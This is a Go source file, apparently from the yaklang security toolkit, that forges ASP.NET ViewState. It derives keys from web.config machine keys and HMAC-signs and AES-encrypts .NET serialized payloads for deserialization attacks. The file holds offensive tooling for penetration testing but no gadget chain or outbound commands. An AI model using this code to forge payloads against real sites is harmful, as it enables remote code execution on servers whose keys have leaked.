//nolint:makezero
package dotnet

// Dotnet Serialization functions related to viewstate

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha1"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"path"
	"strings"

	"github.com/yaklang/yaklang/common/log"
	"github.com/yaklang/yaklang/common/yak/yaklib/codec"
)

// viewStateRandReader is injectable for deterministic tests. Production code
// always uses crypto/rand.Reader.
var viewStateRandReader io.Reader = rand.Reader

// sp800108HMACSHA512 implements the SP800-108 HMAC-SHA512 key derivation function.
// outLen is the desired output length in bytes (not bits).
func sp800108HMACSHA512(key []byte, label []byte, context []byte, outLen int) []byte {
	hLen := sha512.Size
	n := (outLen + hLen - 1) / hLen
	out := make([]byte, 0, n*hLen)

	for i := 1; i <= n; i++ {
		h := hmac.New(sha512.New, key)

		var ctr [4]byte
		binary.BigEndian.PutUint32(ctr[:], uint32(i))
		h.Write(ctr[:])
		h.Write(label)
		h.Write([]byte{0x00})
		h.Write(context)

		var l [4]byte
		binary.BigEndian.PutUint32(l[:], uint32(outLen*8))
		h.Write(l[:])

		out = append(out, h.Sum(nil)...)
	}

	return out[:outLen]
}

func GenerateViewstateHMAC(data string, algo string, hexKey string) (string, error) {
	var hmacHash []byte

	key, err := hex.DecodeString(hexKey)
	if err != nil {
		return "", fmt.Errorf("dotnet: invalid hex validation key: %w", err)
	}

	switch strings.ToLower(algo) {
	case "sha1":
		h := hmac.New(sha1.New, key)
		h.Write([]byte(data))
		hmacHash = h.Sum(nil)
	case "sha256":
		h := hmac.New(sha256.New, key)
		h.Write([]byte(data))
		hmacHash = h.Sum(nil)
	default:
		return "", fmt.Errorf("dotnet: unsupported validation algorithm %q (supported: sha1, sha256)", algo)
	}

	return hex.EncodeToString(hmacHash), nil
}

// hex decode the generator and 'fix the endianness', a.k.a reverse the bytes since this is basically always going to be the same.
func GeneratorToArray(input string) ([]byte, error) {
	if len(input) != 8 {
		return nil, fmt.Errorf("dotnet: invalid generator %q, expected 8 hex characters (4 bytes)", input)
	}
	decodedBytes, err := hex.DecodeString(input)
	if err != nil {
		return nil, fmt.Errorf("dotnet: invalid hex generator %q: %w", input, err)
	}

	for i, j := 0, len(decodedBytes)-1; i < j; i, j = i+1, j-1 {
		decodedBytes[i], decodedBytes[j] = decodedBytes[j], decodedBytes[i]
	}

	return decodedBytes, nil
}

// Takes payloadData, a machineKey, and a generator (can be empty) and returns a base64 encoded, signed payload.
// payloadData should be a dotnet serialized payload. The legacy ViewState MAC
// mode defaults to HMAC-SHA256; use CreateViewstatePayloadWithAlg to select
// sha1 explicitly.
func CreateViewstatePayload(payloadData string, machineKey string, generator string) (string, error) {
	return CreateViewstatePayloadWithAlg(payloadData, machineKey, generator, "sha256")
}

// CreateViewstatePayloadWithAlg is CreateViewstatePayload with an explicit
// validation algorithm ("sha256" default or "sha1").
func CreateViewstatePayloadWithAlg(payloadData string, machineKey string, generator string, validationAlg string) (string, error) {
	// turn the hardcoded generator into an expected form to sign it
	generatorArray, err := GeneratorToArray(generator)
	if err != nil {
		return "", err
	}
	payloadAndGenerator := payloadData + string(generatorArray)

	if validationAlg == "" {
		validationAlg = "sha256"
	}

	// get the HMAC signature using hardcoded key
	hmacHex, err := GenerateViewstateHMAC(payloadAndGenerator, validationAlg, machineKey)
	if err != nil {
		return "", err
	}

	log.Debugf("dotnet: viewstate HMAC=%s, payload length=%d", hmacHex, len(payloadData))

	// convert it into bytes
	hmacDecoded, err := hex.DecodeString(hmacHex)
	if err != nil {
		return "", fmt.Errorf("dotnet: could not decode computed HMAC %q: %w", hmacHex, err)
	}

	// append the signature, encode it all, ship it
	payloadDataWithHmac := payloadData + string(hmacDecoded)

	return base64.StdEncoding.EncodeToString([]byte(payloadDataWithHmac)), nil
}

// Formats the provided webpath to the required "specificPurpose" format. Used with SP800-108 to derive the needed keys.
func getPurpose(webPath string) string {
	dirname := path.Dir(webPath)
	dirnameCaps := strings.ToUpper(dirname)
	path := strings.TrimPrefix(webPath, "/")
	path = strings.TrimSuffix(path, "/")
	path = strings.ReplaceAll(path, ".", "_")
	pathCaps := strings.ToUpper(strings.ReplaceAll(path, "/", "_"))

	return lookupValue("viewstate_template_source_prefix") + dirnameCaps + "%" + lookupValue("viewstate_type_prefix") + pathCaps
}

// EncryptViewState encrypts and signs the viewstate using the provided keys and algorithms.
func EncryptViewState(plaintext []byte, encryptionKey []byte, validationKey []byte, validationAlg string, encryptionAlg string) ([]byte, error) {
	var data []byte
	log.Debugf("dotnet: viewstate validation key length=%d, encryption key length=%d", len(validationKey), len(encryptionKey))

	encryptionAlg = strings.ToLower(encryptionAlg)
	switch encryptionAlg {
	case "aes":
		padded := codec.PKCS7Padding(plaintext)

		block, err := aes.NewCipher(encryptionKey)
		if err != nil {
			return nil, fmt.Errorf("dotnet: invalid AES decryption key: %w", err)
		}

		// generating iv to start the buffer we'll return
		data = make([]byte, aes.BlockSize)
		if _, err := io.ReadFull(viewStateRandReader, data); err != nil {
			return nil, fmt.Errorf("dotnet: failed to generate viewstate IV: %w", err)
		}

		ciphertext := make([]byte, len(padded))
		cipher.NewCBCEncrypter(block, data).CryptBlocks(ciphertext, padded)
		data = append(data, ciphertext...)

	default:
		return nil, fmt.Errorf("dotnet: unsupported encryption algorithm %q (supported: aes)", encryptionAlg)
	}

	// sign it
	var mac []byte
	switch strings.ToLower(validationAlg) {
	case "sha1":
		log.Debugf("dotnet: using viewstate validation algo sha1")
		h := hmac.New(sha1.New, validationKey)
		h.Write(data)
		mac = h.Sum(nil)
	case "sha256", "":
		log.Debugf("dotnet: using viewstate validation algo sha256")
		h := hmac.New(sha256.New, validationKey)
		h.Write(data)
		mac = h.Sum(nil)
	default:
		return nil, fmt.Errorf("dotnet: unsupported validation algorithm %q (supported: sha1, sha256)", validationAlg)
	}

	return append(data, mac...), nil
}

/*
Protect implements the data protection APIs in dotnet, which can be pulled directly from web.config content, in order to encrypt content that is used in deserialization functions in modern applications. This is the function you will want to use to produce an encrypt and signed .NET serialization payload. By default the output is not URL encoded.
*/
func Protect(decryptionKeyHex string, validationKeyHex string, validationAlg string, encryptionAlg string, webPath string, payload []byte) (string, error) {
	derivedDecryptionKey, derivedValidationKey, err := DeriveKeys(decryptionKeyHex, validationKeyHex, webPath)
	if err != nil {
		return "", fmt.Errorf("dotnet: failed to derive viewstate keys: %w", err)
	}

	encrypted, err := EncryptViewState(payload, derivedDecryptionKey, derivedValidationKey, validationAlg, encryptionAlg)
	if err != nil {
		return "", fmt.Errorf("dotnet: failed to encrypt viewstate: %w", err)
	}

	return base64.StdEncoding.EncodeToString(encrypted), nil
}

// Derives the "actual" encryption and signing keys based on the provided web path.
func DeriveKeys(decryptionKeyHex string, validationKeyHex string, webPath string) ([]byte, []byte, error) {
	decryptionKey, err := hex.DecodeString(decryptionKeyHex)
	if err != nil {
		return nil, nil, fmt.Errorf("dotnet: invalid hex decryption key %q: %w", decryptionKeyHex, err)
	}

	validationKey, err := hex.DecodeString(validationKeyHex)
	if err != nil {
		return nil, nil, fmt.Errorf("dotnet: invalid hex validation key %q: %w", validationKeyHex, err)
	}

	label := lookupValue("viewstate_purpose_label") // static "primary purpose" for asp.net stuff
	context := getPurpose(webPath)

	derivedDecryptionKey := sp800108HMACSHA512(decryptionKey, []byte(label), []byte(context), len(decryptionKey))
	derivedValidationKey := sp800108HMACSHA512(validationKey, []byte(label), []byte(context), len(validationKey))

	return derivedDecryptionKey, derivedValidationKey, nil
}
